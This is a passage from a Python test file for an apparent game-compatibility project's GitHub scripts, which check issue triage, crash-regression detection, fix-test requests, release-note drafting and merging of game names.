        assert [(m, p_) for m, p_, _ in calls] == [("POST", "repos/o/r/issues/1/comments"), ("POST", "repos/o/r/issues/9/comments"),
                                                  ("PATCH", "repos/o/r/issues/9")]
        assert "Also seen by another player" in calls[0][2]["body"] and "#1" in calls[1][2]["body"]
        assert calls[2][2] == {"state": "closed", "state_reason": "duplicate"}
        calls.clear()
        assert lc.triage_issue("o/r", gh_issue(9, form("Portal 2"))) == "needs log"
        assert calls[-2][2]["body"] == issue_triage.NUDGE and calls[-1][2] == {"labels": [issue_triage.NEEDS_LOG]}
        calls.clear()
        assert lc.triage_issue("o/r", gh_issue(9, form("Portal 2", log=ZIP))) == "" and not calls, "a log: nothing"
        assert lc.triage_issue("o/r", gh_issue(9, form("GTAV"), association="COLLABORATOR")) == "" and not calls, \
            "the repository's own people's issues are left alone"
        assert lc.triage_issue("o/r", gh_issue(9, form("Portal 2"), labels=["enhancement"])) == "" and not calls
    finally:
        lc.gh, lc.pages = real


def auto_regression_places_and_fix_test() -> None:
    a = auto_issues
    def r(id_, pc5, level="menu", ending="crashed", sig="page-fault:read@d3d11.dll", game="steam-1", linked=1, **extra):
        return dict(id=id_, at=1797000000 + id_, game=game, build="h:1:9:9", ending=ending, signature=sig if ending in a.BAD else "",
                    pc5=pc5, level=level, linked=linked, console="c", **extra)
    rows = [r(1, "2.7.0", level="playable", ending="closed"), r(2, "2.7.1"), r(3, "2.7.1"), r(4, "2.7.2")]
    assert a.regression("steam-1", "page-fault:read@d3d11.dll", ["h:1"], rows) == ("2.7.0", "2.7.1")
    assert a.regression("steam-1", "page-fault:read@d3d11.dll", ["other"], rows) is None, "another build"
    assert a.regression("steam-1", "page-fault:read@d3d11.dll", ["h:1"], [dict(rows[0], linked=0)] + rows[1:]) is None, \
        "only a linked console's play counts"
    assert a.regression("steam-1", "page-fault:read@d3d11.dll", ["h:1"], rows[1:]) is None, "never worked"
    body = a.issue_body("Game", {"game": "steam-1", "sig": "exit:c0000005", "builds": ["h:1"], "newest": "2.7.1", "last": 1797000000,
                                 "regression": ["2.7.0", "2.7.1"]}, {"why": ["x"], "rows": []}, rows[1], "", rows, set())
    assert "Worked on 2.7.0, failing since 2.7.1." in body
    # Where crashes happen most: a module in two games or more, linked consoles only, the top 5.
    now = 1797000100
    many = [r(10, "2.7.1", game="steam-1", sig="exception:c0000005@libgallium_wgl.dll"),
            r(11, "2.7.1", game="steam-2", sig="page-fault:read@libgallium_wgl.dll"),
            r(12, "2.7.1", game="steam-3", sig="page-fault:read@libgallium_wgl.dll"),
            r(13, "2.7.1", game="steam-3", sig="page-fault:read@xaudio2_9.dll"),
            r(14, "2.7.1", game="steam-4", sig="page-fault:read@xaudio2_9.dll", linked=0),
            r(15, "2.7.1", game="steam-5", sig="page-fault:read@game"), r(16, "2.7.1", game="steam-6", sig="page-fault:read@game"),
            r(17, "2.7.1", game="steam-7", sig="exit:c0000005")]
    real = a.row_unsupported
    a.row_unsupported = lambda row: False
    try:
        assert a.crash_places(many, now) == [("libgallium_wgl.dll", 3)]
        assert a.crash_places([dict(x, at=1) for x in many], now) == [], "only the last days"
    finally:
        a.row_unsupported = real
    body = a.summary_body([], [("libgallium_wgl.dll", 3)])
    assert "### Most common crash places" in body and "- `libgallium_wgl.dll` — 3 games" in body
    assert "crash places" not in a.summary_body([]), "nothing to say: no section"
    assert "- Game — asked to test the fix in PC5 2.7.2 (#5)" in a.summary_body([["2026-12-21", "test fix", "#5", "Game: PC5 2.7.2"]])
    # "fix ready": the reporter asked to test; their own linked console playing it on that PC5 closes it.
    import hashlib
    said = a.test_fix_comment("2.7.2")
    assert a.TEST_FIX.search(said).group(1) == "2.7.2" and "PC5 2.7.2" in said
    mine = hashlib.sha256(b"octo-cat").hexdigest()
    issue = {"user": {"login": "Octo-Cat"}}
    played = [r(20, "2.7.2", level="playable", ending="closed", account=mine)]
    assert a.reporter_played(issue, {"steam-1"}, "2.7.2", 1797000000, played)
    assert not a.reporter_played(issue, {"steam-1"}, "2.7.2", 1797000000, [dict(played[0], pc5="2.7.1")]), "an older PC5"
    assert not a.reporter_played(issue, {"steam-1"}, "2.7.2", 1797000000, [dict(played[0], account="x")]), "another console"
    assert not a.reporter_played(issue, {"steam-1"}, "2.7.2", 1797000030, played), "played before it was asked"
    assert not a.reporter_played(issue, {"steam-2"}, "2.7.2", 1797000000, played), "another game"
    assert a.issue_server_games(gh_issue(1, '<!-- pc5-report: {"game":"steam-1"} -->'), [], {}) == {"steam-1"}
    # Asked only once a PC5 newer than the one it was reported on is out: that one can't have the fix.
    assert a.fix_to_test(gh_issue(1, form("A", pc5="2.7.0")), "2.7.1") and not a.fix_to_test(gh_issue(1, form("A", pc5="2.7.0")), "2.7.0")
    assert not a.fix_to_test(gh_issue(1, form("A", pc5="2.7.1-test2")), "2.7.0") and a.fix_to_test(gh_issue(1, form("A", pc5="")), "2.7.0")
    assert not a.fix_to_test(gh_issue(1, '<!-- pc5-report: {"game":"g","pc5":"2.7.1"} -->'), "2.7.1")
    assert a.fix_to_test(gh_issue(1, '<!-- pc5-auto: {"game":"g","newest":"2.6.3-test13"} -->'), "2.7.0")
    assert not a.fix_to_test(gh_issue(1, form("A")), "")
    rel = [("2026-12-22T16:26:29Z", "2.7.2"), ("2026-12-25T19:51:07Z", "2.7.3-test1"), ("2026-12-26T02:30:00Z", "2.7.3-test2")]
    assert a.release_after(rel, "2026-12-25T19:00:00Z") == "2.7.3-test2", "a test version out after the label"
    assert a.release_after(rel, "2026-12-26T03:00:00Z") == "", "nothing out since the label: wait"
    assert a.release_after(rel, "") == "", "no label time: wait"
    # The ask names the newest PC5 whose code holds the fix, never one published later from older code.
    holds = {"2.7.3-test1", "2.7.3-test2"}
    assert a.fix_release(rel, lambda v: v in holds) == "2.7.3-test2"
    assert a.fix_release(rel + [("2026-12-27T00:00:00Z", "2.7.2-hotfix")], lambda v: v in holds) == "2.7.3-test2", \
        "a later release from older code"
    assert a.fix_release(rel, lambda v: False) == "", "nothing holds it yet: wait"
    assert a.tag_has("o/r", "", "2.7.2", {}) is False and a.tag_has("o/r", "abc", "", {}) is False
    seen = {("abc", "2.7.2"): False, ("abc", "2.7.3-test2"): True}
    assert a.tag_has("o/r", "abc", "2.7.3-test2", seen) and not a.tag_has("o/r", "abc", "2.7.2", seen)


def release_notes_drafted() -> None:
    rn = release_notes
    assert rn.next_version("2.7.0", "2.7.0") == "2.7.1" and rn.next_version("2.7.0", "2.7.2") == "2.7.2"
    assert rn.next_version("2.7.0", "2.6.3-test13") == "2.7.1" and rn.next_version("", "2.7.0") == "2.7.0"
    since = "2026-12-10T00:00:00Z"
    def closed(number, title, body="", labels=(), reason="completed", at="2026-12-15T00:00:00Z", **extra):
        return dict(number=number, title=title, body=body, labels=[{"name": n} for n in labels], state_reason=reason,
                    closed_at=at, **extra)
    issues = [closed(5, "GTAV: crashes or closes (reported in PC5)", form("GTAV")), closed(7, "Faster library", labels=["enhancement"]),
              closed(8, "Updater fails")]
    assert all(rn.included(i, since) for i in issues)
    assert not rn.included(closed(9, "x", reason="duplicate"), since) and not rn.included(closed(9, "x", reason="not_planned"), since)
    assert not rn.included(closed(9, "x", at="2026-12-01T00:00:00Z"), since), "closed before the release"
    assert not rn.included(closed(9, "x", labels=["fixed (automatic)"]), since), "fixed in a release out already"
    assert not rn.included(closed(9, "x", pull_request={}), since)
    text = rn.draft("2.7.1", "2.7.0", since, issues)
    assert text.index("### Improved") < text.index("### Fixed")
    assert "- Faster library (#7)" in text and "- Updater fails (#8)" in text
    assert "- **Grand Theft Auto V** (#5): crashes or closes" in text, text
    assert "No issues" in rn.draft("2.7.1", "2.7.0", since, [])


def same_program_and_menu_since() -> None:
    # Issues about one program under two names share the oldest one's name; a game closed as not
    # running that consoles reached the menu of since needs testing (anti-cheat stays).
    c = compatibility_list
    assert c.program_key("Elliot-Win64-Shipping.exe") == "elliot-win64-shipping"
    assert c.program_key("C:\\Games\\Elliot\\Elliot-Win64-Shipping.exe\nmore") == "elliot-win64-shipping"
    assert c.program_key("Game.exe") == "" and c.program_key("Launcher.exe") == "" and c.program_key("") == ""
    old = {"game": "The Adventures of Elliot The Millennium Tales", "edition": "", "created": "2026-11-01T00:00:00Z",
           "program": "elliot-win64-shipping"}
    new = {"game": "The Adventures", "edition": "v1.1.0", "created": "2026-12-15T00:00:00Z", "program": "elliot-win64-shipping"}
    other = {"game": "Some Game", "edition": "", "created": "2026-12-15T00:00:00Z", "program": ""}
    c.same_program([old, new, other])
    assert new["game"] == old["game"] and new["edition"] == "v1.1.0" and other["game"] == "Some Game"
    one = {"game": "Remothered: Red Nun's Legacy", "edition": "", "created": "2026-11-01T00:00:00Z", "program": "game-x"}
    two = {"game": "Beast of Reincarnation", "edition": "", "created": "2026-12-01T00:00:00Z", "program": "game-x"}
    c.same_program([one, two])
    assert two["game"] == "Beast of Reincarnation", "names that don't overlap are different games"
    assert c.program_key("pythonw.exe") == "" and c.program_key("Win-Shipping.exe") == ""
    row = {"shown": c.UNRESOLVED, "closed_at": "2026-11-16T16:55:39Z"}
    assert c.menu_since(row, {"menu": 2, "last": 1798003542})
    assert not c.menu_since(row, {"menu": 0, "last": 1798003542}), "only started"
    assert not c.menu_since(row, {"menu": 2, "last": 1790000000}), "before it was closed"
    assert not c.menu_since(row, None)
    assert not c.menu_since(dict(row, shown=c.ANTI_CHEAT), {"menu": 2, "last": 1798003542})


def main() -> int:
    assert callable(compatibility_list.issue_reports) and "keep open" in no_reply.KEEP
    malware_comments_hidden()
    closed_before_keeps_the_row()
    name_splits_from_its_version()
    names_are_cleaned()
    played_results_win()
    unresolved_needs_its_label()
    fix_ready_closes_once_played()
    auto_signatures()
    auto_thresholds()
    auto_fix_ready_and_scrub()
    auto_summary_badges()
    linked_by_server_or_fails_open()
    duplicates_by_game()
    logs_asked_for()
    linked_issue_triaged()
    auto_regression_places_and_fix_test()
    release_notes_drafted()
    same_program_and_menu_since()
    print("GitHub scripts passed: they load; an earlier issue that closed a game keeps its row, the new one is "
          "labelled; a version after a game's name goes to its own column; names are cleaned; a game a console played shows as working; "
          "unresolved only by its label; a fix-ready issue closes once a console played its game; automatic issues: "
          "signatures, thresholds, fix-ready logs and cleaning; the summary's badges; an account is linked as the "
          "results server says, and a server that can't be asked closes nothing; duplicates by game go to the open issue with "
          "their details; an issue without a log is asked once and closed after two days, opened again on its author's "
          "reply; regressions, crash places, the reporter asked to test a fix; release notes drafted; one program under two names "
          "is one game; a game that reached its menu since it was closed as not running needs testing")
    return 0

if __name__ == "__main__":
    sys.exit(main())
